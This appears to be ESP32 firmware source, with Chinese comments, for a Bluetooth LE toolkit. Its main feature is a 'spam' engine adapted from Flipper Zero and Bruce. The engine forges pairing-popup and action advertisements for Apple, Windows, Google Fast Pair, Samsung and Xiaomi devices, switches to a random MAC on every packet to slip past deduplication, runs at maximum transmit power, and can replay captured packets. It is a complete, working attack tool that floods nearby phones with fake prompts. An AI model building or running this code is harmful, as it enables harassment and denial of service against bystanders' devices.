#include "ble_tools.h"
#include "config.h"
#include "logutil.h"

#include <BLEDevice.h>
#include <esp_gap_ble_api.h>
#include <esp_bt.h>
#include <esp_random.h>
#include <esp_idf_version.h>
#include <string.h>
#include <vector>

// Bluedroid 在 IDF 4.x / 5.x 之间改过这几个成员名，这里统一掉：
//   4.x : scan_rst.ble_adv / adv_start_cmpl
//   5.x : scan_rst.adv_data / adv_start_cmplt
#if ESP_IDF_VERSION_MAJOR >= 5
#define BLE_SCAN_ADV(p)         ((p).adv_data)
#define BLE_ADV_START_STATUS(p) ((p).adv_start_cmplt.status)
#else
#define BLE_SCAN_ADV(p)         ((p).ble_adv)
#define BLE_ADV_START_STATUS(p) ((p).adv_start_cmpl.status)
#endif

namespace {

// ================= 设备表 =================
BleDev g_dev[BLE_MAX_DEV];
int    g_devCount = 0;

volatile bool g_scanRun = false;
uint32_t g_scanStopAt = 0;
bool     g_scanParamsReady = false;

// ================= 广播调度 =================
// 照着 Bruce / Flipper 那套模型：先让广播"挂" advMs，再停 gapMs，然后换包。
// 只发 20ms 就掐掉，手机扫描窗口有 70% 概率完全没看见——这是之前不弹的主因之一。
enum : uint8_t { ADV_IDLE = 0, ADV_CONFIG, ADV_STARTING, ADV_STOPPING };

volatile uint8_t g_advState = ADV_IDLE;
volatile bool g_advOn = false;
uint32_t g_advStart = 0;
uint32_t g_nextSend = 0;
uint32_t g_stateSince = 0;
bool     g_connectable = false;   // true = ADV_IND，可连接，手机会弹"连接请求"

volatile bool g_spamRun = false;
bool     g_custom = false;
bool     g_learnMode = false;
uint8_t  g_learnBuf[31];
uint8_t  g_learnLen = 0;

uint16_t g_advMs = 80;          // 每次广播停留时间
uint16_t g_gapMs = 20;          // 两次之间的空档
uint32_t g_spamSent = 0;
uint32_t g_genIdx = 0;

uint8_t  g_advBuf[31];
uint8_t  g_advLen = 0;

volatile bool g_advRun = false; // 自定义广播保活

uint32_t g_rateWinStart = 0;
uint16_t g_rateCount = 0;
volatile uint16_t g_rate = 0;

esp_ble_adv_params_t  g_advParams;
esp_ble_scan_params_t g_scanParams;

// ================= 模板：Apple ProximityPair =================
// 来源：Flipper Zero ble_spam / Bruce ble_spam.cpp（apple_devices 表）
struct AppleDev { const char* name; uint16_t id; };
const AppleDev APPLE_DEVS[] = {
  {"AirPods Pro",               0x0E20},
  {"AirPods Pro 2",             0x1420},
  {"AirPods Pro 2 USB-C",       0x2420},
  {"AirPods 4 ANC",             0x2820},
  {"AirPods 4",                 0x2920},
  {"AirPods Max USB-C",         0x2B20},
  {"Beats Powerbeats Pro 2",    0x2C20},
  {"Beats Solo 3",              0x0620},
  {"AirPods Max",               0x0A20},
  {"Beats Flex",                0x1020},
  {"AirTag",                    0x0055},
  {"Hermes AirTag",             0x0030},
  {"AirPods",                   0x0220},
  {"AirPods 2",                 0x0F20},
  {"AirPods 3",                 0x1320},
  {"Powerbeats 3",              0x0320},
  {"Powerbeats Pro",            0x0B20},
  {"Beats Solo Pro",            0x0C20},
  {"Beats Studio Buds",         0x1120},
  {"Beats X",                   0x0520},
  {"Beats Studio 3",            0x0920},
  {"Beats Studio Pro",          0x1720},
  {"Beats Fit Pro",             0x1220},
  {"Beats Studio Buds+",        0x1620},
  {"Beats Solo 4",              0x2520},
  {"Beats Solo Buds",           0x2620},
  {"Powerbeats Fit",            0x2F20},
};
const int APPLE_DEV_N = sizeof(APPLE_DEVS) / sizeof(APPLE_DEVS[0]);

// AirTag / Hermes 不属于"耳机音箱"，纯耳机模式下排除，避免弹出一堆追踪器提示
bool isTagId(uint16_t id) { return id == 0x0055 || id == 0x0030; }

// 耳机模式只放音频设备；Not Your Device 变体只在"全部"模式里出现
bool g_ppAudioOnly = true;
bool g_ppNotYour   = false;

// NearbyAction 动作码（Apple Action 弹窗）
const uint8_t NA_ACTIONS[] = {0x13, 0x24, 0x05, 0x27, 0x20, 0x19, 0x1E,
                              0x09, 0x2F, 0x02, 0x0B, 0x01, 0x06, 0x0D, 0x2B};
const int NA_N = sizeof(NA_ACTIONS) / sizeof(NA_ACTIONS[0]);

// ================= 模板：其它平台 =================
const char* WIN_NAMES[] = {"Surface Pen", "Surface Buds", "Arc Mouse",
                           "Xbox Controller", "Surface Headphones"};
const int WIN_N = sizeof(WIN_NAMES) / sizeof(WIN_NAMES[0]);

// Fast Pair 型号（3 字节 model id）
const uint32_t FP_MODELS[] = {
  0x0001F0, 0x000047, 0x00000A, 0x00000B, 0x00000D, 0x000007, 0x000009,
  0x000048, 0x001000, 0x00B727, 0x01E5CE, 0x0200F0, 0x00F7D4, 0x1E89A7,
  0x0577B1, 0x05A9BC, 0xCD8256, 0x821F66, 0xF52494, 0x718FA4, 0x92BBBD,
  0xD446A7, 0x2D7A23, 0x038B91, 0x02F637, 0x04ACFC, 0x04AA91, 0x05A963,
};
const int FP_N = sizeof(FP_MODELS) / sizeof(FP_MODELS[0]);

// Galaxy Watch 型号字节
const uint8_t WATCH_MODELS[] = {0x1A, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06,
                                0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C, 0x11,
                                0x12, 0x13, 0x14, 0x15, 0x16, 0x17, 0x18};
const int WATCH_N = sizeof(WATCH_MODELS) / sizeof(WATCH_MODELS[0]);

// Galaxy Buds 颜色码（3 字节）
const uint32_t BUDS_MODELS[] = {0xEE7A0C, 0x9D1700, 0x39EA48, 0xA7C62C,
                                0x850116, 0x3D8F41, 0x3B6D02, 0xAE063C,
                                0xB8B905, 0xEAAA17, 0xD30704, 0x9DB006};
const int BUDS_N = sizeof(BUDS_MODELS) / sizeof(BUDS_MODELS[0]);

// 小米 MiBeacon 产品 ID（米家能看到；MIUI 不弹窗，见 README）
const uint16_t MI_PIDS[] = {0x0B8E, 0x0098, 0x0F4E, 0x03B0, 0x01AA};
const int MI_N = sizeof(MI_PIDS) / sizeof(MI_PIDS[0]);

// ================= 生成器编号 =================
enum Gen { G_APPLE_PP = 0, G_APPLE_NA, G_WIN, G_FASTPAIR, G_SAM_WATCH, G_SAM_BUDS, G_MI, G_N };
std::vector<int> g_pool;

// ================= 工具 =================
String bdaToStr(const uint8_t* m) {
  char b[18];
  snprintf(b, sizeof(b), "%02x:%02x:%02x:%02x:%02x:%02x",
           m[0], m[1], m[2], m[3], m[4], m[5]);
  return String(b);
}

String parseName(const uint8_t* d, uint8_t len) {
  uint8_t i = 0;
  while (d && i + 1 < len) {
    uint8_t l = d[i];
    if (l == 0) break;
    if ((int)i + 1 + l > (int)len) break;
    uint8_t t = d[i + 1];
    if ((t == 0x09 || t == 0x08) && l >= 2) {
      String s;
      for (uint8_t k = 0; k < l - 1; k++) {
        char c = (char)d[i + 2 + k];
        if (c >= 32 && c < 127) s += c;
      }
      if (s.length()) return s;
    }
    i = (uint8_t)(i + l + 1);
  }
  return "";
}

bool isAppleFinder(const uint8_t* d, uint8_t len) {
  uint8_t i = 0;
  while (d && i + 3 < len) {
    uint8_t l = d[i];
    if (l == 0) break;
    if ((int)i + 1 + l > (int)len) break;
    if (d[i + 1] == 0xFF && l >= 4 && d[i + 2] == 0x4C && d[i + 3] == 0x00) {
      if (i + 4 < len && d[i + 4] == 0x12) return true;
    }
    i = (uint8_t)(i + l + 1);
  }
  return false;
}

void onAdvResult(const uint8_t* bda, int rssi, uint8_t addrType,
                 const uint8_t* ad, uint8_t adLen,
                 const uint8_t* rsp, uint8_t rspLen) {
  int idx = -1;
  for (int i = 0; i < g_devCount; i++) {
    if (memcmp(g_dev[i].bda, bda, 6) == 0) { idx = i; break; }
  }
  if (idx < 0) {
    if (g_devCount >= BLE_MAX_DEV) return;
    idx = g_devCount++;
    memset(&g_dev[idx], 0, sizeof(BleDev));
    memcpy(g_dev[idx].bda, bda, 6);
    String m = bdaToStr(bda);
    strncpy(g_dev[idx].mac, m.c_str(), sizeof(g_dev[idx].mac) - 1);
    g_dev[idx].addrType = addrType;
  }
  g_dev[idx].rssi = (int8_t)rssi;
  g_dev[idx].seen++;
  g_dev[idx].lastMs = millis();

  if (ad && adLen) {
    uint8_t n = adLen > sizeof(g_dev[idx].adv) ? (uint8_t)sizeof(g_dev[idx].adv) : adLen;
    memcpy(g_dev[idx].adv, ad, n);
    g_dev[idx].advLen = n;
  }

  String nm = parseName(ad, adLen);
  if (!nm.length()) nm = parseName(rsp, rspLen);
  if (nm.length()) {
    strncpy(g_dev[idx].name, nm.c_str(), sizeof(g_dev[idx].name) - 1);
    g_dev[idx].name[sizeof(g_dev[idx].name) - 1] = 0;
  }
  if (isAppleFinder(ad, adLen) || isAppleFinder(rsp, rspLen)) g_dev[idx].tracker = true;
}

// ================= 包体构造 =================
// Apple ProximityPair（配对弹窗），31 字节，格式来自 Flipper / Bruce：
//   1E FF 4C 00 | 07 19 | prefix | idH idL | 55 | 随机3 | 00 00 | 随机16
void buildApplePP() {
  int idx = 0;
  for (int t = 0; t < 12; t++) {
    idx = (int)(esp_random() % APPLE_DEV_N);
    if (!g_ppAudioOnly || !isTagId(APPLE_DEVS[idx].id)) break;
  }
  const AppleDev& d = APPLE_DEVS[idx];
  const uint8_t prefix = (g_ppNotYour && (esp_random() % 8 == 0)) ? 0x01 : 0x07;
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x1E; b[i++] = 0xFF; b[i++] = 0x4C; b[i++] = 0x00;
  b[i++] = 0x07; b[i++] = 0x19;
  b[i++] = prefix;
  b[i++] = (uint8_t)(d.id >> 8);
  b[i++] = (uint8_t)(d.id & 0xFF);
  b[i++] = 0x55;
  for (int k = 0; k < 3; k++) b[i++] = (uint8_t)(esp_random() & 0xFF);   // 电量
  b[i++] = 0x00; b[i++] = 0x00;                                          // color / reserved
  for (int k = 0; k < 16; k++) b[i++] = (uint8_t)(esp_random() & 0xFF);  // 加密段
  g_advLen = i;   // 31
}

// Apple NearbyAction（Action 弹窗）：Flags + 0A FF 4C 00 0F 05 flags action 随机3
void buildAppleNA() {
  uint8_t action = NA_ACTIONS[esp_random() % NA_N];
  uint8_t flags = 0xC0;
  if (action == 0x20 && (esp_random() & 1)) flags--;
  if (action == 0x09 && (esp_random() & 1)) flags = 0x40;

  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x02; b[i++] = 0x01; b[i++] = 0x06;
  b[i++] = 0x0A; b[i++] = 0xFF; b[i++] = 0x4C; b[i++] = 0x00;
  b[i++] = 0x0F; b[i++] = 0x05;
  b[i++] = flags;
  b[i++] = action;
  for (int k = 0; k < 3; k++) b[i++] = (uint8_t)(esp_random() & 0xFF);
  g_advLen = i;   // 14
}

// Windows Swift Pair：名字必须写在厂商数据里
//   Flags | len FF 06 00 03 00 80 <name>
void buildWin() {
  const char* name = WIN_NAMES[esp_random() % WIN_N];
  size_t n = strlen(name);
  if (n > 18) n = 18;
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x02; b[i++] = 0x01; b[i++] = 0x06;
  b[i++] = (uint8_t)(6 + n);
  b[i++] = 0xFF; b[i++] = 0x06; b[i++] = 0x00;
  b[i++] = 0x03; b[i++] = 0x00; b[i++] = 0x80;
  memcpy(&b[i], name, n); i += (uint8_t)n;
  g_advLen = i;
}

// Google Fast Pair：03 03 2C FE | 06 16 2C FE m0 m1 m2 | 02 0A rssi
void buildFastPair() {
  uint32_t m = FP_MODELS[esp_random() % FP_N];
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x03; b[i++] = 0x03; b[i++] = 0x2C; b[i++] = 0xFE;
  b[i++] = 0x06; b[i++] = 0x16; b[i++] = 0x2C; b[i++] = 0xFE;
  b[i++] = (uint8_t)((m >> 16) & 0xFF);
  b[i++] = (uint8_t)((m >> 8) & 0xFF);
  b[i++] = (uint8_t)(m & 0xFF);
  b[i++] = 0x02; b[i++] = 0x0A;
  b[i++] = (uint8_t)(int8_t)(-100 + (int)(esp_random() % 120));
  g_advLen = i;   // 14
}

// Samsung Galaxy Watch EasySetup（15 字节厂商数据 + Flags）
void buildSamWatch() {
  const uint8_t model = WATCH_MODELS[esp_random() % WATCH_N];
  const uint8_t d[15] = {0x0E, 0xFF, 0x75, 0x00, 0x01, 0x00, 0x02, 0x00,
                         0x01, 0x01, 0xFF, 0x00, 0x00, 0x43, model};
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x02; b[i++] = 0x01; b[i++] = 0x06;
  memcpy(&b[i], d, 15);
  i = (uint8_t)(i + 15);
  g_advLen = i;   // 18
}

// Samsung Galaxy Buds（31 字节整包，塞满后没有位置放 Flags）
void buildSamBuds() {
  uint32_t m = BUDS_MODELS[esp_random() % BUDS_N];
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 27;   b[i++] = 0xFF; b[i++] = 0x75; b[i++] = 0x00;
  b[i++] = 0x42; b[i++] = 0x09; b[i++] = 0x81; b[i++] = 0x02;
  b[i++] = 0x14; b[i++] = 0x15; b[i++] = 0x03; b[i++] = 0x21;
  b[i++] = 0x01; b[i++] = 0x09;
  b[i++] = (uint8_t)((m >> 16) & 0xFF);
  b[i++] = (uint8_t)((m >> 8) & 0xFF);
  b[i++] = 0x01;
  b[i++] = (uint8_t)(m & 0xFF);
  b[i++] = 0x06; b[i++] = 0x3C; b[i++] = 0x94; b[i++] = 0x8E;
  b[i++] = 0x00; b[i++] = 0x00; b[i++] = 0x00; b[i++] = 0x00;
  b[i++] = 0xC7; b[i++] = 0x00;
  b[i++] = 0x10; b[i++] = 0xFF; b[i++] = 0x75;   // 真实耳机带的截断第二条记录
  g_advLen = i;   // 31
}

// 小米 MiBeacon（0xFE95）——米家 App 能发现，MIUI 不弹窗
void buildMiBeacon() {
  uint16_t pid = MI_PIDS[esp_random() % MI_N];
  uint8_t* b = g_advBuf;
  uint8_t i = 0;
  b[i++] = 0x02; b[i++] = 0x01; b[i++] = 0x06;
  b[i++] = 0x0F; b[i++] = 0x16; b[i++] = 0x95; b[i++] = 0xFE;
  b[i++] = 0x50; b[i++] = 0x20;
  b[i++] = (uint8_t)(pid & 0xFF);
  b[i++] = (uint8_t)(pid >> 8);
  b[i++] = (uint8_t)(esp_random() & 0xFF);        // 帧计数器
  for (int k = 0; k < 6; k++) b[i++] = (uint8_t)(esp_random() & 0xFF);
  b[i++] = 0x64;
  g_advLen = i;   // 19
}

void buildPacket() {
  if (g_learnMode) return;          // 学来的包原样发
  if (g_custom) return;             // 自定义广播：包体已就绪
  if (g_pool.empty()) { g_advLen = 0; return; }

  int gen = g_pool[(g_genIdx++) % g_pool.size()];
  switch (gen) {
    case G_APPLE_PP:   buildApplePP();   break;
    case G_APPLE_NA:   buildAppleNA();   break;
    case G_WIN:        buildWin();       break;
    case G_FASTPAIR:   buildFastPair();  break;
    case G_SAM_WATCH:  buildSamWatch();  break;
    case G_SAM_BUDS:   buildSamBuds();   break;
    case G_MI:         buildMiBeacon();  break;
    default:           g_advLen = 0;     break;
  }
}

// ================= 广播状态机 =================
void setNextMac() {
  uint8_t rnd[6];
  esp_fill_random(rnd, 6);
  rnd[0] = (uint8_t)((rnd[0] & 0x3F) | 0xC0);   // 静态随机地址
  esp_ble_gap_set_rand_addr(rnd);
}

void gapCb(esp_gap_ble_cb_event_t event, esp_ble_gap_cb_param_t* param) {
  switch (event) {
    case ESP_GAP_BLE_SCAN_PARAM_SET_COMPLETE_EVT:
      g_scanParamsReady = true;
      if (g_scanRun) esp_ble_gap_start_scanning(0);
      break;

    case ESP_GAP_BLE_SCAN_RESULT_EVT:
      if (param->scan_rst.search_evt == ESP_GAP_SEARCH_INQ_RES_EVT) {
#if ESP_IDF_VERSION_MAJOR >= 5
        const uint8_t* rsp = param->scan_rst.scan_rsp;
        uint8_t rspLen = param->scan_rst.scan_rsp_len;
#else
        const uint8_t* rsp = nullptr;
        uint8_t rspLen = 0;
#endif
        onAdvResult(param->scan_rst.bda,
                    param->scan_rst.rssi,
                    (uint8_t)param->scan_rst.ble_addr_type,
                    BLE_SCAN_ADV(param->scan_rst), param->scan_rst.adv_data_len,
                    rsp, rspLen);
      }
      break;

    case ESP_GAP_BLE_ADV_STOP_COMPLETE_EVT:
      if (g_advState == ADV_STOPPING) {
        g_advOn = false;
        g_advState = ADV_IDLE;
        g_nextSend = millis() + g_gapMs;   // 完全停下后才算空档开始
      }
      break;

    case ESP_GAP_BLE_ADV_DATA_RAW_SET_COMPLETE_EVT:
      if (g_advState == ADV_CONFIG) {
        g_advState = ADV_STARTING;
        if (esp_ble_gap_start_advertising(&g_advParams) != ESP_OK) g_advState = ADV_IDLE;
      }
      break;

    case ESP_GAP_BLE_ADV_START_COMPLETE_EVT:
      if (BLE_ADV_START_STATUS(*param) == ESP_BT_STATUS_SUCCESS) {
        g_advOn = true;
        g_advStart = millis();
        g_spamSent++;
        g_rateCount++;
      } else {
        g_advOn = false;
      }
      g_advState = ADV_IDLE;
      break;

    case ESP_GAP_BLE_SCAN_STOP_COMPLETE_EVT:
      g_scanRun = false;
      break;

    default:
      break;
  }
}

// 每个 tick 推进一步：挂够时间 -> 请求停 -> 等 STOP_COMPLETE -> 空档 -> 换包重挂
void advTick() {
  uint32_t now = millis();

  // 看门狗：部分机型在"其实没在广播"时不回 STOP_COMPLETE，别卡死
  if (g_advState != ADV_IDLE && (now - g_stateSince) > 600) {
    g_advState = ADV_IDLE;
    g_advOn = false;
    g_nextSend = now + 30;
  }

  if (g_advOn && (now - g_advStart) >= g_advMs) {
    g_advState = ADV_STOPPING;             // 等控制器真停下来再换包，否则新包发不出去
    g_stateSince = now;
    esp_ble_gap_stop_advertising();
    return;
  }

  if (g_advOn || g_advState != ADV_IDLE) return;
  if ((int32_t)(now - g_nextSend) < 0) return;

  buildPacket();
  if (g_advLen == 0) { g_nextSend = now + 50; return; }

  setNextMac();                            // 每包换 MAC，绕开系统按地址去重
  if (esp_ble_gap_config_adv_data_raw(g_advBuf, g_advLen) == ESP_OK) {
    g_advState = ADV_CONFIG;
    g_stateSince = now;
  } else {
    g_nextSend = now + 20;                 // 控制器还没就绪，稍后再试
  }
}

}  // namespace

// ======================================================================
namespace BleTools {

void begin() {
  BLEDevice::init(FW_NAME);
  esp_ble_gap_register_callback(gapCb);
  esp_ble_tx_power_set(ESP_BLE_PWR_TYPE_ADV, ESP_PWR_LVL_P9);   // 拉满发射功率

  memset(&g_scanParams, 0, sizeof(g_scanParams));
  g_scanParams.scan_type          = BLE_SCAN_TYPE_ACTIVE;
  g_scanParams.own_addr_type      = BLE_ADDR_TYPE_PUBLIC;
  g_scanParams.scan_filter_policy = BLE_SCAN_FILTER_ALLOW_ALL;
  g_scanParams.scan_interval      = 0x50;
  g_scanParams.scan_window        = 0x30;
  g_scanParams.scan_duplicate     = (esp_ble_scan_duplicate_t)0;
  esp_ble_gap_set_scan_params(&g_scanParams);

  memset(&g_advParams, 0, sizeof(g_advParams));
  g_advParams.adv_int_min       = 0x20;                     // 20ms
  g_advParams.adv_int_max       = 0x28;                     // 25ms
  g_advParams.adv_type          = ADV_TYPE_NONCONN_IND;
  g_advParams.own_addr_type     = BLE_ADDR_TYPE_RANDOM;     // 配合 set_rand_addr
  g_advParams.channel_map       = ADV_CHNL_ALL;
  g_advParams.adv_filter_policy = ADV_FILTER_ALLOW_SCAN_ANY_CON_ANY;

  logAdd("BLE 已初始化 (Bluedroid GAP)");
}

void loop() {
  if (g_scanRun && g_scanStopAt && (int32_t)(millis() - g_scanStopAt) >= 0) scanStop();

  if (millis() - g_rateWinStart >= 1000) {
    g_rate = g_rateCount;
    g_rateCount = 0;
    g_rateWinStart = millis();
  }

  if (g_spamRun) advTick();

  if (g_advRun && !g_advOn && g_advState == ADV_IDLE && (int32_t)(millis() - g_nextSend) >= 0) {
    if (esp_ble_gap_config_adv_data_raw(g_advBuf, g_advLen) == ESP_OK) g_advState = ADV_CONFIG;
    else g_nextSend = millis() + 300;
  }
}

// ---------------- 扫描 ----------------
void scanStart(uint32_t seconds) {
  if (g_scanRun) return;
  g_spamRun = false;
  esp_ble_gap_stop_advertising();
  g_advState = ADV_IDLE;
  g_advOn = false;
  g_devCount = 0;
  g_scanStopAt = seconds ? millis() + seconds * 1000UL : 0;
  g_scanRun = true;
  if (g_scanParamsReady) esp_ble_gap_start_scanning(0);
  else esp_ble_gap_set_scan_params(&g_scanParams);
  logAdd("BLE 扫描开始");
}

void scanStop() {
  if (!g_scanRun) return;
  g_scanRun = false;
  esp_ble_gap_stop_scanning();
  logAdd("BLE 扫描停止, " + String(g_devCount) + " 台设备");
}

bool scanRunning() { return g_scanRun; }

int deviceCount() { return g_devCount; }

String devicesJson() {
  String s = "[";
  for (int i = 0; i < g_devCount; i++) {
    if (i) s += ",";
    s += "{\"mac\":\"" + String(g_dev[i].mac) + "\"";
    s += ",\"name\":\"" + jsonEscape(String(g_dev[i].name)) + "\"";
    s += ",\"rssi\":" + String((int)g_dev[i].rssi);
    s += ",\"t\":" + String(g_dev[i].tracker ? 1 : 0);
    s += ",\"seen\":" + String(g_dev[i].seen);
    s += ",\"ms\":" + String(g_dev[i].lastMs);
    // 原始广播十六进制：抓不到型号时，可以把自己 iPhone 开的"隔空投送/热点"广播抄下来
    s += ",\"hex\":\"";
    for (uint8_t k = 0; k < g_dev[i].advLen; k++) {
      char h[3];
      snprintf(h, sizeof(h), "%02x", g_dev[i].adv[k]);
      s += h;
    }
    s += "\"}";
  }
  s += "]";
  return s;
}

// ---------------- 广播 ----------------
void spamStart(const String& set, uint16_t advMs, uint16_t gapMs) {
  if (g_spamRun) return;
  if (g_scanRun) scanStop();

  g_custom    = false;
  g_learnMode = false;

  String base = set;
  if (base.endsWith("-hard")) base = base.substring(0, base.length() - 5);   // 兼容旧参数
  bool allSets = (base.length() == 0 || base == "all" || base == "mix");
  if (base == "win") base = "windows";
  if (base == "mi")  base = "xiaomi";

  // 耳机配对（干净）默认；apple-all 才带 AirTag；apple-action 是电视那类动作弹窗
  // apple-conn / apple-conn-action = 可连接广播（ADV_IND），手机弹的是"连接请求"
  g_ppAudioOnly = true;
  g_ppNotYour   = false;
  g_connectable = false;
  if (base == "apple-conn" || base == "apple-connect") {
    base = "apple";
    g_connectable = true;
  } else if (base == "apple-conn-action") {
    base = "apple-action";
    g_connectable = true;
  }

  bool wantPP = false, wantNA = false;
  if (allSets || base == "apple" || base == "apple-audio") {
    wantPP = true;
  } else if (base == "apple-all") {
    wantPP = true;
    g_ppAudioOnly = false;
    g_ppNotYour = true;
  } else if (base == "apple-action" || base == "apple-tv" || base == "tv") {
    wantNA = true;
  }

  g_pool.clear();
  auto add = [&](int g) { g_pool.push_back(g); };
  if (wantPP)  add(G_APPLE_PP);
  if (wantNA)  add(G_APPLE_NA);
  if (allSets || base == "windows") { add(G_WIN); }
  if (allSets || base == "google")  { add(G_FASTPAIR); }
  if (allSets || base == "samsung") { add(G_SAM_WATCH); add(G_SAM_BUDS); }
  if (allSets || base == "xiaomi")  { add(G_MI); }
  if (g_pool.empty()) { for (int g = 0; g < G_N; g++) add(g); }

  g_advMs = advMs ? advMs : 80;
  g_gapMs = gapMs ? gapMs : 20;
  if (g_advMs < 20)  g_advMs = 20;
  if (g_advMs > 400) g_advMs = 400;
  if (g_gapMs < 3)   g_gapMs = 3;

  // 可连接 / 不可连接：ADV_IND 才会让手机弹"连接请求"式的配对框
  g_advParams.adv_type = g_connectable ? ADV_TYPE_IND : ADV_TYPE_NONCONN_IND;
  if (g_connectable) {
    g_advParams.adv_int_min = 0x20;
    g_advParams.adv_int_max = 0x20;
  } else {
    g_advParams.adv_int_min = 0x20;
    g_advParams.adv_int_max = 0x28;
  }

  g_spamSent = 0;
  g_genIdx   = 0;
  g_rateCount = 0;
  g_rateWinStart = millis();
  g_advOn = false;
  g_advState = ADV_IDLE;
  g_nextSend = millis();
  g_spamRun = true;

  logAdd(String("BLE 广播: ") + set + "  窗口 " + String(g_advMs) + "ms / 空档 " +
         String(g_gapMs) + "ms / " + String((int)g_pool.size()) + " 个模板");
}

void spamStop() {
  if (!g_spamRun && !g_advRun) return;
  g_spamRun = false;
  g_advRun  = false;
  g_learnMode = false;
  esp_ble_gap_stop_advertising();
  g_advOn = false;
  g_advState = ADV_IDLE;
  logAdd("BLE 广播停止, 累计 " + String(g_spamSent) + " 包");
}

bool spamRunning() { return g_spamRun; }
uint32_t spamSent() { return g_spamSent; }
uint16_t spamRate() { return g_rate; }

// ---------------- 学包 ----------------
bool spamLearn(int idx, uint16_t advMs, uint16_t gapMs) {
  if (g_spamRun) return false;
  if (idx < 0 || idx >= g_devCount) return false;
  if (g_dev[idx].advLen < 4) return false;
  if (g_scanRun) scanStop();

  memcpy(g_learnBuf, g_dev[idx].adv, g_dev[idx].advLen);
  g_learnLen = g_dev[idx].advLen;
  g_advLen = g_learnLen;
  memcpy(g_advBuf, g_learnBuf, g_learnLen);

  g_learnMode = true;
  g_custom    = false;
  g_advMs = advMs ? advMs : 80;
  g_gapMs = gapMs ? gapMs : 20;
  g_spamSent = 0;
  g_rateCount = 0;
  g_rateWinStart = millis();
  g_advOn = false;
  g_advState = ADV_IDLE;
  g_nextSend = millis();
  g_spamRun = true;

  logAdd("学包连发: [" + String(g_dev[idx].name) + "] " + String(g_learnLen) + " 字节");
  return true;
}

// ---------------- 自定义广播 ----------------
void advStart(const String& name) {
  g_spamRun = false;
  g_custom  = true;
  g_learnMode = false;
  if (g_scanRun) scanStop();

  uint8_t n = (uint8_t)name.length();
  if (n > 26) n = 26;
  g_advBuf[0] = 0x02; g_advBuf[1] = 0x01; g_advBuf[2] = 0x06;
  g_advBuf[3] = (uint8_t)(n + 1);
  g_advBuf[4] = 0x09;
  memcpy(g_advBuf + 5, name.c_str(), n);
  g_advLen = (uint8_t)(5 + n);

  g_advParams.adv_type = ADV_TYPE_NONCONN_IND;   // 自定义广播不做可连接
  g_nextSend = millis();
  g_advOn = false;
  g_advState = ADV_IDLE;
  g_advRun = true;
  logAdd("BLE 自定义广播: " + name);
}

void advStop() {
  g_advRun = false;
  esp_ble_gap_stop_advertising();
  g_advOn = false;
  g_advState = ADV_IDLE;
}

bool advRunning() { return g_advRun; }

}  // namespace BleTools
